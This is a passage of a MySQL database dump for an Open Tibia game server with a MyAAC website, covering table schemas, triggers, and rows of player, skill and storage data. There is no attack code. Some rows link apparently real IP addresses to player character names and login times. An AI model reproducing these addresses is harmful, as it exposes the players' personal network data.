(3500, '', 'Light Magic Missile Rune', '', 0, 3, 1, 0, 0, 0, 0, 0, 0, 2287, 0, '[]', 0),
(3501, '', 'Heavy Magic Missile Rune', '', 0, 3, 1, 3, 0, 0, 0, 0, 0, 2311, 0, '[]', 0),
(3502, '', 'Explosion Rune', '', 0, 3, 1, 6, 0, 0, 0, 0, 0, 2313, 0, '[]', 0),
(3503, '', 'Sudden Death Rune', '', 0, 3, 1, 15, 0, 0, 0, 0, 0, 2268, 0, '[]', 0),
(3504, '', 'Icicle Rune', '', 0, 3, 1, 3, 0, 0, 0, 0, 0, 2271, 0, '[]', 0),
(3505, '', 'Avalanche Rune', '', 0, 3, 1, 3, 0, 0, 0, 0, 0, 2274, 0, '[]', 0),
(3506, '', 'Stone Shower Rune', '', 0, 3, 1, 3, 0, 0, 0, 0, 0, 2288, 0, '[]', 0),
(3507, '', 'Thunderstorm Rune', '', 0, 3, 1, 3, 0, 0, 0, 0, 0, 2315, 0, '[]', 0),
(3508, '', 'Stalagmite Rune', '', 0, 3, 1, 3, 0, 0, 0, 0, 0, 2292, 0, '[]', 0),
(3509, '', 'Holy Missile Rune', '', 0, 3, 1, 3, 0, 0, 0, 0, 0, 2295, 0, '[3,\"3\",\"7\",\"11\"]', 0),
(3510, '', 'Super Sudden Death Rune', '', 0, 3, 400, 80, 0, 0, 0, 0, 0, 2263, 0, '[1,2,\"1\",\"5\",\"9\",\"2\",\"6\",\"10\"]', 0),
(3511, '', 'Destroy Field Rune', '', 0, 3, 1, 3, 0, 0, 0, 0, 0, 2261, 0, '[]', 0),
(3512, '', 'Magic Wall Rune', '', 0, 3, 1, 9, 0, 0, 0, 0, 0, 2293, 0, '[]', 0),
(3513, '', 'Wild Growth Rune', '', 0, 3, 1, 8, 0, 0, 0, 0, 0, 2269, 0, '[2,\"2\",\"6\",\"10\"]', 0),
(3514, '', 'Paralyze Rune', '', 0, 3, 1, 18, 0, 0, 0, 0, 0, 2278, 0, '[2,\"2\",\"6\",\"10\"]', 0);

-- --------------------------------------------------------

--
-- Table structure for table `myaac_videos`
--

CREATE TABLE `myaac_videos` (
  `id` int(11) NOT NULL,
  `title` varchar(100) NOT NULL DEFAULT '',
  `youtube_id` varchar(20) NOT NULL,
  `author` varchar(50) NOT NULL DEFAULT '',
  `ordering` int(11) NOT NULL DEFAULT 0,
  `hidden` tinyint(1) NOT NULL DEFAULT 0
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

-- --------------------------------------------------------

--
-- Table structure for table `myaac_visitors`
--

CREATE TABLE `myaac_visitors` (
  `ip` varchar(45) NOT NULL,
  `lastvisit` int(11) NOT NULL DEFAULT 0,
  `page` varchar(2048) NOT NULL
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

--
-- Dumping data for table `myaac_visitors`
--

INSERT INTO `myaac_visitors` (`ip`, `lastvisit`, `page`) VALUES
('156.208.63.119', 1733365980, '/?characters/Deymon');

-- --------------------------------------------------------

--
-- Table structure for table `myaac_weapons`
--

CREATE TABLE `myaac_weapons` (
  `id` int(11) NOT NULL,
  `level` int(11) NOT NULL DEFAULT 0,
  `maglevel` int(11) NOT NULL DEFAULT 0,
  `vocations` varchar(100) NOT NULL DEFAULT ''
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

-- --------------------------------------------------------

--
-- Table structure for table `pagseguro_transactions`
--

CREATE TABLE `pagseguro_transactions` (
  `transaction_code` varchar(36) NOT NULL,
  `name` varchar(200) DEFAULT NULL,
  `payment_method` varchar(50) NOT NULL,
  `status` varchar(50) NOT NULL,
  `item_count` int(11) NOT NULL,
  `data` datetime NOT NULL
) ENGINE=MyISAM DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `paypal_donations`
--

CREATE TABLE `paypal_donations` (
  `id` int(11) NOT NULL,
  `account_id` int(11) NOT NULL,
  `character_name` varchar(255) NOT NULL,
  `amount` decimal(10,2) NOT NULL,
  `points` int(11) NOT NULL,
  `status` enum('pending','completed','rejected') NOT NULL DEFAULT 'pending',
  `date` datetime NOT NULL DEFAULT current_timestamp(),
  `admin_note` varchar(255) DEFAULT NULL
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

-- --------------------------------------------------------

--
-- Table structure for table `players`
--

CREATE TABLE `players` (
  `id` int(11) NOT NULL,
  `name` varchar(255) NOT NULL,
  `world_id` tinyint(3) UNSIGNED NOT NULL DEFAULT 0,
  `group_id` int(11) NOT NULL DEFAULT 1,
  `account_id` int(11) NOT NULL DEFAULT 0,
  `level` int(11) NOT NULL DEFAULT 1,
  `vocation` int(11) NOT NULL DEFAULT 0,
  `health` int(11) NOT NULL DEFAULT 150,
  `healthmax` int(11) NOT NULL DEFAULT 150,
  `experience` bigint(20) UNSIGNED NOT NULL DEFAULT 0,
  `lookbody` int(11) NOT NULL DEFAULT 0,
  `lookfeet` int(11) NOT NULL DEFAULT 0,
  `lookhead` int(11) NOT NULL DEFAULT 0,
  `looklegs` int(11) NOT NULL DEFAULT 0,
  `looktype` int(11) NOT NULL DEFAULT 136,
  `lookaddons` int(11) NOT NULL DEFAULT 0,
  `lookmount` int(11) NOT NULL DEFAULT 0,
  `maglevel` int(11) NOT NULL DEFAULT 0,
  `mana` int(11) NOT NULL DEFAULT 0,
  `manamax` int(11) NOT NULL DEFAULT 0,
  `manaspent` bigint(20) UNSIGNED NOT NULL DEFAULT 0,
  `soul` int(10) UNSIGNED NOT NULL DEFAULT 0,
  `town_id` int(11) NOT NULL DEFAULT 0,
  `posx` int(11) NOT NULL DEFAULT 0,
  `posy` int(11) NOT NULL DEFAULT 0,
  `posz` int(11) NOT NULL DEFAULT 0,
  `conditions` blob NOT NULL,
  `cap` int(11) NOT NULL DEFAULT 0,
  `sex` int(11) NOT NULL DEFAULT 0,
  `lastlogin` bigint(20) UNSIGNED NOT NULL DEFAULT 0,
  `lastip` int(10) UNSIGNED NOT NULL DEFAULT 0,
  `save` tinyint(1) NOT NULL DEFAULT 1,
  `skull` tinyint(3) UNSIGNED NOT NULL DEFAULT 0,
  `skulltime` int(11) NOT NULL DEFAULT 0,
  `rank_id` int(11) NOT NULL DEFAULT 0,
  `guildnick` varchar(255) NOT NULL DEFAULT '',
  `lastlogout` bigint(20) UNSIGNED NOT NULL DEFAULT 0,
  `blessings` tinyint(4) NOT NULL DEFAULT 0,
  `pvp_blessing` tinyint(1) NOT NULL DEFAULT 0,
  `balance` bigint(20) UNSIGNED NOT NULL DEFAULT 0,
  `stamina` bigint(20) UNSIGNED NOT NULL DEFAULT 151200000 COMMENT 'stored in miliseconds',
  `direction` int(11) NOT NULL DEFAULT 2,
  `loss_experience` int(11) NOT NULL DEFAULT 100,
  `loss_mana` int(11) NOT NULL DEFAULT 100,
  `loss_skills` int(11) NOT NULL DEFAULT 100,
  `loss_containers` int(11) NOT NULL DEFAULT 100,
  `loss_items` int(11) NOT NULL DEFAULT 100,
  `premend` int(11) NOT NULL DEFAULT 0 COMMENT 'NOT IN USE BY THE SERVER',
  `online` tinyint(1) NOT NULL DEFAULT 0,
  `marriage` int(10) UNSIGNED NOT NULL DEFAULT 0,
  `promotion` int(11) NOT NULL DEFAULT 0,
  `deleted` int(11) NOT NULL DEFAULT 0,
  `description` varchar(255) NOT NULL DEFAULT '',
  `ip` varchar(17) NOT NULL DEFAULT '0',
  `offlinetraining_time` smallint(5) UNSIGNED NOT NULL DEFAULT 43200,
  `offlinetraining_skill` int(11) NOT NULL DEFAULT -1,
  `broadcasting` tinyint(4) DEFAULT 0,
  `viewers` int(11) DEFAULT 0,
  `created` int(11) NOT NULL DEFAULT 0,
  `hidden` tinyint(1) NOT NULL DEFAULT 0,
  `comment` text NOT NULL,
  `auction_balance` int(11) NOT NULL DEFAULT 0,
  `exphist_lastexp` bigint(20) DEFAULT 0,
  `exphist_worst_day` bigint(20) NOT NULL DEFAULT 0,
  `exphist_worst_exp` bigint(20) NOT NULL DEFAULT 0,
  `exphist_best_day` bigint(20) NOT NULL DEFAULT 0,
  `exphist_best_exp` bigint(20) NOT NULL DEFAULT 0,
  `exphist1` bigint(20) NOT NULL DEFAULT 0,
  `exphist2` bigint(20) NOT NULL DEFAULT 0,
  `exphist3` bigint(20) NOT NULL DEFAULT 0,
  `exphist4` bigint(20) NOT NULL DEFAULT 0,
  `exphist5` bigint(20) NOT NULL DEFAULT 0,
  `exphist6` bigint(20) NOT NULL DEFAULT 0,
  `exphist7` bigint(20) NOT NULL DEFAULT 0,
  `auction_balance_g` int(11) NOT NULL DEFAULT 0,
  `reborn` int(11) NOT NULL DEFAULT 0,
  `attr_points` int(11) NOT NULL DEFAULT 0,
  `special_rate_loot` int(11) NOT NULL DEFAULT 0,
  `lookwings` int(11) NOT NULL DEFAULT 0,
  `lookaura` int(11) NOT NULL DEFAULT 0,
  `lookshader` int(11) NOT NULL DEFAULT 0,
  `lookbirds` int(11) NOT NULL DEFAULT 0,
  `secure` int(11) NOT NULL DEFAULT 1
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

--
-- Dumping data for table `players`
--

INSERT INTO `players` (`id`, `name`, `world_id`, `group_id`, `account_id`, `level`, `vocation`, `health`, `healthmax`, `experience`, `lookbody`, `lookfeet`, `lookhead`, `looklegs`, `looktype`, `lookaddons`, `lookmount`, `maglevel`, `mana`, `manamax`, `manaspent`, `soul`, `town_id`, `posx`, `posy`, `posz`, `conditions`, `cap`, `sex`, `lastlogin`, `lastip`, `save`, `skull`, `skulltime`, `rank_id`, `guildnick`, `lastlogout`, `blessings`, `pvp_blessing`, `balance`, `stamina`, `direction`, `loss_experience`, `loss_mana`, `loss_skills`, `loss_containers`, `loss_items`, `premend`, `online`, `marriage`, `promotion`, `deleted`, `description`, `ip`, `offlinetraining_time`, `offlinetraining_skill`, `broadcasting`, `viewers`, `created`, `hidden`, `comment`, `auction_balance`, `exphist_lastexp`, `exphist_worst_day`, `exphist_worst_exp`, `exphist_best_day`, `exphist_best_exp`, `exphist1`, `exphist2`, `exphist3`, `exphist4`, `exphist5`, `exphist6`, `exphist7`, `auction_balance_g`, `reborn`, `attr_points`, `special_rate_loot`, `lookwings`, `lookaura`, `lookshader`, `lookbirds`, `secure`) VALUES
(6464, 'Rook Sample', 0, 1, 1, 8, 0, 185, 185, 4200, 118, 114, 38, 57, 136, 0, 0, 0, 35, 35, 0, 100, 1, 0, 0, 0, '', 400, 1, 0, 0, 1, 0, 0, 0, '', 0, 0, 0, 0, 151200000, 2, 100, 100, 100, 100, 100, 0, 0, 0, 0, 0, '', '0', 43200, -1, 0, 0, 1697707832, 1, '', 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1),
(6465, 'Sorcerer Sample', 0, 1, 1, 8, 1, 185, 185, 4200, 118, 114, 38, 57, 136, 0, 0, 0, 35, 35, 0, 100, 1, 0, 0, 0, '', 400, 1, 0, 0, 1, 0, 0, 0, '', 0, 0, 0, 0, 151200000, 2, 100, 100, 100, 100, 100, 0, 0, 0, 0, 0, '', '0', 43200, -1, 0, 0, 1697707832, 1, '', 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1),
(6466, 'Druid Sample', 0, 1, 1, 8, 2, 185, 185, 4200, 118, 114, 38, 57, 136, 0, 0, 0, 35, 35, 0, 100, 1, 1000, 1000, 7, '', 400, 1, 0, 0, 1, 0, 0, 0, '', 0, 63, 0, 0, 151200000, 2, 70, 100, 100, 100, 100, 0, 0, 0, 0, 0, '', '102.46.74.249', 43200, -1, 0, 0, 1697707832, 1, '', 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1),
(6467, 'Paladin Sample', 0, 1, 1, 8, 3, 185, 185, 4200, 118, 114, 38, 57, 136, 0, 0, 0, 35, 35, 0, 100, 1, 0, 0, 0, '', 400, 1, 0, 0, 1, 0, 0, 0, '', 0, 0, 0, 0, 151200000, 2, 100, 100, 100, 100, 100, 0, 0, 0, 0, 0, '', '0', 43200, -1, 0, 0, 1697707832, 1, '', 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1),
(6468, 'Knight Sample', 0, 1, 1, 8, 4, 185, 185, 4200, 118, 114, 38, 57, 136, 0, 0, 0, 35, 35, 0, 100, 1, 0, 0, 0, '', 400, 1, 0, 0, 1, 0, 0, 0, '', 0, 0, 0, 0, 151200000, 2, 100, 100, 100, 100, 100, 0, 0, 0, 0, 0, '', '41.43.236.34', 43200, -1, 0, 0, 1697707832, 1, '', 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1),
(7533, 'Cblade', 0, 6, 1, 410017, 2, 2050230, 2050230, 1148809412980057636, 114, 116, 78, 114, 1394, 3, 0, 156, 12300305, 12300305, 290465280, 100, 1, 995, 1000, 7, '', 2050440, 1, 1769880554, 1993089221, 1, 0, 0, 0, '', 1769880578, 63, 0, 0, 151200000, 2, 70, 100, 100, 100, 100, 0, 0, 0, 0, 0, '', '197.32.204.118', 43200, -1, 0, 0, 1709568590, 0, '', 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 2402, 1429, 4, 0, 1),
(7536, 'asdasdsadsadasdsadsa', 0, 1, 1, 8, 1, 185, 185, 4200, 95, 95, 95, 132, 136, 3, 0, 0, 35, 35, 0, 100, 1, 999, 1000, 7, '', 2525400, 0, 0, 0, 1, 0, 0, 0, '', 0, 63, 0, 0, 151200000, 2, 70, 100, 100, 100, 100, 0, 0, 0, 0, 1, '', '197.192.193.67', 43200, -1, 0, 0, 1709579433, 0, '', 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1),
(7587, 'Messo', 0, 6, 1, 3458, 1, 17435, 17435, 687971001700, 114, 114, 114, 114, 151, 3, 0, 0, 103535, 103535, 0, 100, 1, 994, 1001, 7, '', 288165, 1, 1769948615, 1993089221, 1, 0, 0, 0, '', 1769948981, 63, 0, 2974500, 151200000, 2, 70, 100, 100, 100, 100, 0, 1, 0, 0, 0, '', '197.32.204.118', 43200, -1, 0, 0, 1709824555, 0, '', 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 2401, 2396, 25, 2083, 1),
(373082, 'Aboamen', 0, 6, 1, 18, 1, 5235, 5235, 69700, 114, 114, 114, 132, 132, 1, 2449, 0, 30306, 30335, 0, 200, 1, 1000, 996, 7, '', 285030, 1, 1769881129, 1993089221, 1, 0, 0, 0, '', 1769881577, 63, 0, 1029504910, 151200000, 2, 70, 100, 100, 100, 100, 0, 0, 0, 0, 0, '', '197.32.204.118', 43200, -1, 0, 0, 1732225941, 0, '', 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1588, 1538, 29, 2114, 1),
(379137, 'Mahmoud', 0, 6, 1, 8, 2, 185, 185, 4200, 118, 114, 38, 57, 136, 0, 0, 0, 35, 35, 0, 100, 1, 0, 0, 0, '', 400, 1, 0, 0, 1, 0, 0, 0, '', 0, 0, 0, 0, 151200000, 2, 70, 100, 100, 100, 100, 0, 0, 0, 0, 0, '', '0', 43200, -1, 0, 0, 1769883340, 0, '', 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1);

--
-- Triggers `players`
--
DELIMITER $$
CREATE TRIGGER `oncreate_players` AFTER INSERT ON `players` FOR EACH ROW BEGIN
	INSERT INTO `player_skills` (`player_id`, `skillid`, `value`) VALUES (NEW.`id`, 0, 10);
	INSERT INTO `player_skills` (`player_id`, `skillid`, `value`) VALUES (NEW.`id`, 1, 10);
	INSERT INTO `player_skills` (`player_id`, `skillid`, `value`) VALUES (NEW.`id`, 2, 10);
	INSERT INTO `player_skills` (`player_id`, `skillid`, `value`) VALUES (NEW.`id`, 3, 10);
	INSERT INTO `player_skills` (`player_id`, `skillid`, `value`) VALUES (NEW.`id`, 4, 10);
	INSERT INTO `player_skills` (`player_id`, `skillid`, `value`) VALUES (NEW.`id`, 5, 10);
	INSERT INTO `player_skills` (`player_id`, `skillid`, `value`) VALUES (NEW.`id`, 6, 10);
END
$$
DELIMITER ;
DELIMITER $$
CREATE TRIGGER `ondelete_players` BEFORE DELETE ON `players` FOR EACH ROW BEGIN
	DELETE FROM `bans` WHERE `type` IN (2, 5) AND `value` = OLD.`id`;
	UPDATE `houses` SET `owner` = 0 WHERE `owner` = OLD.`id`;
END
$$
DELIMITER ;

-- --------------------------------------------------------

--
-- Table structure for table `player_charms`
--

CREATE TABLE `player_charms` (
  `player_id` int(11) NOT NULL,
  `pid` int(11) NOT NULL DEFAULT 0,
  `sid` int(11) NOT NULL DEFAULT 0,
  `itemtype` int(11) NOT NULL DEFAULT 0,
  `count` int(11) NOT NULL DEFAULT 0,
  `attributes` longblob NOT NULL,
  `serial` varchar(255) NOT NULL DEFAULT ''
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `player_deaths`
--

CREATE TABLE `player_deaths` (
  `id` int(11) NOT NULL,
  `player_id` int(11) NOT NULL,
  `date` bigint(20) UNSIGNED NOT NULL,
  `level` int(10) UNSIGNED NOT NULL
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `player_depotitems`
--

CREATE TABLE `player_depotitems` (
  `player_id` int(11) NOT NULL,
  `sid` int(11) NOT NULL COMMENT 'any given range, eg. 0-100 is reserved for depot lockers and all above 100 will be normal items inside depots',
  `pid` int(11) NOT NULL DEFAULT 0,
  `itemtype` int(11) NOT NULL,
  `count` int(11) NOT NULL DEFAULT 0,
  `attributes` blob NOT NULL,
  `serial` varchar(255) NOT NULL DEFAULT ''
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `player_hunting_spawn`
--

CREATE TABLE `player_hunting_spawn` (
  `player_id` int(11) NOT NULL,
  `voc_id` tinyint(4) NOT NULL,
  `spawn_id` tinyint(4) NOT NULL,
  `slot_number` tinyint(4) NOT NULL
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

-- --------------------------------------------------------

--
-- Table structure for table `player_items`
--

CREATE TABLE `player_items` (
  `player_id` int(11) NOT NULL,
  `pid` int(11) NOT NULL DEFAULT 0,
  `sid` int(11) NOT NULL DEFAULT 0,
  `itemtype` int(11) NOT NULL DEFAULT 0,
  `count` int(11) NOT NULL DEFAULT 0,
  `attributes` blob NOT NULL,
  `serial` varchar(255) NOT NULL DEFAULT ''
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `player_killers`
--

CREATE TABLE `player_killers` (
  `kill_id` int(11) NOT NULL,
  `player_id` int(11) NOT NULL
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `player_namelocks`
--

CREATE TABLE `player_namelocks` (
  `player_id` int(11) NOT NULL,
  `name` varchar(255) NOT NULL,
  `new_name` varchar(255) NOT NULL,
  `date` bigint(20) NOT NULL DEFAULT 0
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `player_skills`
--

CREATE TABLE `player_skills` (
  `player_id` int(11) NOT NULL,
  `skillid` tinyint(4) NOT NULL DEFAULT 0,
  `value` int(10) UNSIGNED NOT NULL DEFAULT 0,
  `count` bigint(20) UNSIGNED NOT NULL DEFAULT 0
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

--
-- Dumping data for table `player_skills`
--

INSERT INTO `player_skills` (`player_id`, `skillid`, `value`, `count`) VALUES
(7533, 0, 10, 0),
(7533, 1, 10, 0),
(7533, 2, 79, 0),
(7533, 3, 10, 0),
(7533, 4, 80, 0),
(7533, 5, 10, 0),
(7533, 6, 10, 0),
(7536, 0, 10, 0),
(7536, 1, 10, 0),
(7536, 2, 10, 0),
(7536, 3, 10, 0),
(7536, 4, 10, 0),
(7536, 5, 10, 0),
(7536, 6, 10, 0),
(7587, 0, 10, 2),
(7587, 1, 10, 0),
(7587, 2, 10, 0),
(7587, 3, 10, 0),
(7587, 4, 10, 0),
(7587, 5, 10, 0),
(7587, 6, 10, 0),
(373082, 0, 10, 0),
(373082, 1, 10, 0),
(373082, 2, 10, 0),
(373082, 3, 10, 0),
(373082, 4, 10, 0),
(373082, 5, 10, 0),
(373082, 6, 10, 0),
(379137, 0, 10, 0),
(379137, 1, 10, 0),
(379137, 2, 10, 0),
(379137, 3, 10, 0),
(379137, 4, 10, 0),
(379137, 5, 10, 0),
(379137, 6, 10, 0);

-- --------------------------------------------------------

--
-- Table structure for table `player_spells`
--

CREATE TABLE `player_spells` (
  `player_id` int(11) NOT NULL,
  `name` varchar(255) NOT NULL
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

--
-- Dumping data for table `player_spells`
--

INSERT INTO `player_spells` (`player_id`, `name`) VALUES
(373082, 'Concentration');

-- --------------------------------------------------------

--
-- Table structure for table `player_statements`
--

CREATE TABLE `player_statements` (
  `id` int(11) NOT NULL,
  `player_id` int(11) NOT NULL,
  `channel_id` int(11) NOT NULL DEFAULT 0,
  `text` varchar(255) NOT NULL,
  `date` bigint(20) NOT NULL DEFAULT 0
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `player_storage`
--

CREATE TABLE `player_storage` (
  `player_id` int(11) NOT NULL,
  `key` varchar(32) NOT NULL DEFAULT '0',
  `value` text NOT NULL
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

--
-- Dumping data for table `player_storage`
--

INSERT INTO `player_storage` (`player_id`, `key`, `value`) VALUES
(7533, '', '0'),
(7533, '1500', '-1'),
(7533, '1501', '1'),
(7533, '1502', '-1'),
(7533, '1503', '-1'),
(7533, '1504', '-1'),
(7533, '1505', '-1'),
(7533, '1506', '-1'),
(7533, '1507', '-1'),
(7533, '1508', '-1'),
(7533, '1509', '-1'),
(7533, '1510', '-1'),
(7533, '1511', '-1'),
(7533, '1512', '-1'),
(7533, '1513', '-1'),
(7533, '1514', '-1'),
(7533, '1515', '-1'),
(7533, '1516', '-1'),
(7533, '1517', '-1'),
(7533, '1518', '-1'),
(7533, '1519', '-1'),
(7533, '1520', '-1'),
(7533, '1521', '-1'),
(7533, '1522', '-1'),
(7533, '1523', '-1'),
(7533, '1524', '-1'),
(7533, '1525', '-1'),
(7533, '1526', '-1'),
(7533, '1527', '-1'),
(7533, '1528', '-1'),
(7533, '1529', '-1'),
(7533, '1530', '-1'),
(7533, '1531', '-1'),
(7533, '1532', '-1'),
(7533, '1533', '-1'),
(7533, '1534', '-1'),
(7533, '1535', '-1'),
(7533, '1536', '-1'),
(7533, '1537', '-1'),
(7533, '1538', '-1'),
(7533, '1539', '-1'),
(7533, '1540', '-1'),
(7533, '1541', '-1'),
(7533, '1542', '-1'),
(7533, '1543', '-1'),
(7533, '1544', '-1'),
(7533, '1545', '-1'),
(7533, '1546', '-1'),
(7533, '1547', '-1'),
(7533, '1548', '-1'),
(7533, '1549', '-1'),
(7533, '1550', '-1'),
(7533, '1551', '-1'),
(7533, '1552', '-1'),
(7533, '1553', '-1'),
(7533, '1554', '-1'),
(7533, '1555', '-1'),
(7533, '1556', '-1'),
(7533, '1557', '-1'),
(7533, '1558', '-1'),
(7533, '1559', '-1'),
(7533, '1560', '-1'),
(7533, '1561', '-1'),
(7533, '1562', '-1'),
(7533, '1563', '-1'),
(7533, '1564', '-1'),
(7533, '1565', '-1'),
(7533, '1566', '-1'),
(7533, '1567', '-1'),
(7533, '1568', '-1'),
(7533, '1569', '-1'),
(7533, '1570', '-1'),
(7533, '1571', '-1'),
(7533, '1572', '-1'),
(7533, '1573', '-1'),
(7533, '1574', '-1'),
(7533, '1575', '-1'),
(7533, '1576', '-1'),
(7533, '1577', '-1'),
(7533, '1578', '-1'),
(7533, '1579', '-1'),
(7533, '1580', '-1'),
(7533, '1581', '-1'),
(7533, '1582', '-1'),
(7533, '1583', '-1'),
(7533, '1584', '-1'),
(7533, '1585', '-1'),
(7533, '1586', '-1'),
(7533, '1587', '-1'),
(7533, '1588', '-1'),
(7533, '1589', '-1'),
(7533, '1590', '-1'),
(7533, '1591', '-1'),
(7533, '1592', '-1'),
(7533, '1593', '-1'),
(7533, '1594', '-1'),
(7533, '1595', '-1'),
(7533, '1596', '-1'),
(7533, '1597', '-1'),
(7533, '1598', '-1'),
(7533, '1599', '-1'),
(7533, '1600', '-1'),
(7533, '17011', '1751303744'),
(7533, '17101', '1750311747'),
(7533, '17106', '1750311594'),
(7533, '17109', '1751737987'),
(7533, '17125', '1769880576'),
(7533, '2500', '0'),
(7533, '2584740', '1750748835'),
(7533, '318947', '0'),
(7533, '350201', '0'),
(7533, '350202', '0'),
(7533, '350203', '0'),
(7533, '350204', '0'),
(7533, '350205', '0'),
(7533, '350206', '0'),
(7533, '350207', '0'),
(7533, '350208', '0'),
(7533, '350209', '0'),
(7533, '350210', '0'),
(7533, '350211', '0'),
(7533, '350212', '0'),
(7533, '350213', '0'),
(7533, '350214', '0'),
(7533, '350215', '0'),
(7533, '350216', '0'),
(7533, '350217', '0'),
(7533, '350218', '0'),
(7533, '350219', '0'),
(7533, '350220', '0'),
(7533, '350221', '0'),
(7533, '350222', '0'),
(7533, '350223', '0'),
(7533, '350224', '0'),
(7533, '350225', '0'),
(7533, '350226', '0'),
(7533, '350227', '0'),
(7533, '350228', '0'),
(7533, '350229', '0'),
(7533, '378627', '1'),
(7533, '378628', '1'),
(7533, '378629', '1'),
(7533, '38801', '31'),
(7533, '401110', '0'),
(7533, '401111', '0'),
(7533, '401112', '0'),
(7533, '401113', '0'),
(7533, '401114', '0'),
(7533, '401115', '0'),
(7533, '401116', '0'),
(7533, '401117', '0'),
(7533, '44771', '0'),
(7533, '4541012', '0'),
(7533, '474746', '0'),
(7533, '48951', '0'),
(7533, '48952', '0'),
(7533, '48953', '0'),
(7533, '48954', '0'),
(7533, '48955', '0'),
(7533, '48956', '0'),
(7533, '48957', '0'),
(7533, '48958', '0'),
(7533, '48959', '0'),
(7533, '48960', '0'),
(7533, '48961', '0'),
(7533, '48962', '0'),
(7533, '48963', '0'),
(7533, '48964', '0'),
(7533, '48965', '0'),
(7533, '48966', '0'),
(7533, '48967', '0'),
(7533, '48968', '0'),
(7533, '48969', '0'),
(7533, '48970', '0'),
(7533, '48971', '0'),
(7533, '48972', '0'),
(7533, '48973', '0'),
(7533, '48974', '0'),
(7533, '48975', '0'),
(7533, '48976', '0'),
(7533, '48977', '0'),
(7533, '48978', '0'),
(7533, '48979', '0'),
(7533, '48980', '0'),
(7533, '48981', '0'),
(7533, '48982', '0'),
(7533, '48983', '0'),
(7533, '48984', '0'),
(7533, '48985', '0'),
(7533, '48986', '0'),
(7533, '48987', '0'),
(7533, '48988', '0'),
(7533, '48989', '0'),
(7533, '48990', '0'),
(7533, '48991', '0'),
(7533, '48992', '0'),
(7533, '48993', '0'),
(7533, '48994', '0'),
(7533, '48995', '0'),
(7533, '48996', '0'),
(7533, '48997', '0'),
(7533, '48998', '0'),
(7533, '48999', '0'),
(7533, '49000', '0'),
(7533, '49001', '0'),
(7533, '49002', '0'),
(7533, '49003', '0'),
(7533, '49004', '0'),
(7533, '49005', '0'),
(7533, '49006', '0'),
(7533, '49007', '0'),
(7533, '49008', '0'),
(7533, '49009', '0'),
(7533, '49010', '0'),
(7533, '49011', '0'),
(7533, '49012', '0'),
(7533, '49013', '0'),
(7533, '49014', '0'),
(7533, '49015', '0'),
(7533, '49016', '0'),
(7533, '49017', '0'),
(7533, '49018', '0'),
(7533, '49019', '0'),
(7533, '49020', '0'),
(7533, '49021', '0'),
(7533, '49022', '0'),
(7533, '49023', '0'),
(7533, '49024', '0'),
(7533, '49025', '0'),
(7533, '49026', '0'),
(7533, '49027', '0'),
(7533, '49028', '0'),
(7533, '49029', '0'),
(7533, '49030', '0'),
(7533, '49031', '0'),
(7533, '49032', '0'),
(7533, '49033', '0'),
(7533, '49034', '0'),
(7533, '49035', '0'),
(7533, '49036', '0'),
(7533, '49037', '0'),
(7533, '49038', '0'),
(7533, '49039', '0'),
(7533, '49040', '0'),
(7533, '49041', '0'),
(7533, '49042', '0'),
(7533, '49043', '0'),
(7533, '49044', '0'),
(7533, '49045', '0'),
(7533, '49046', '0'),
(7533, '49047', '0'),
(7533, '49048', '0'),
(7533, '49049', '0'),
(7533, '49050', '0'),
(7533, '65000', '-1'),
(7533, '65001', '0'),
(7533, '65002', '-1'),
(7533, '65003', '-1'),
(7533, '65004', '-1'),
(7533, '65005', '-1'),
(7533, '65006', '-1'),
(7533, '65007', '-1'),
(7533, '65008', '-1'),
(7533, '65009', '-1'),
(7533, '65010', '-1'),
(7533, '65011', '-1'),
(7533, '65012', '-1'),
(7533, '65013', '-1'),
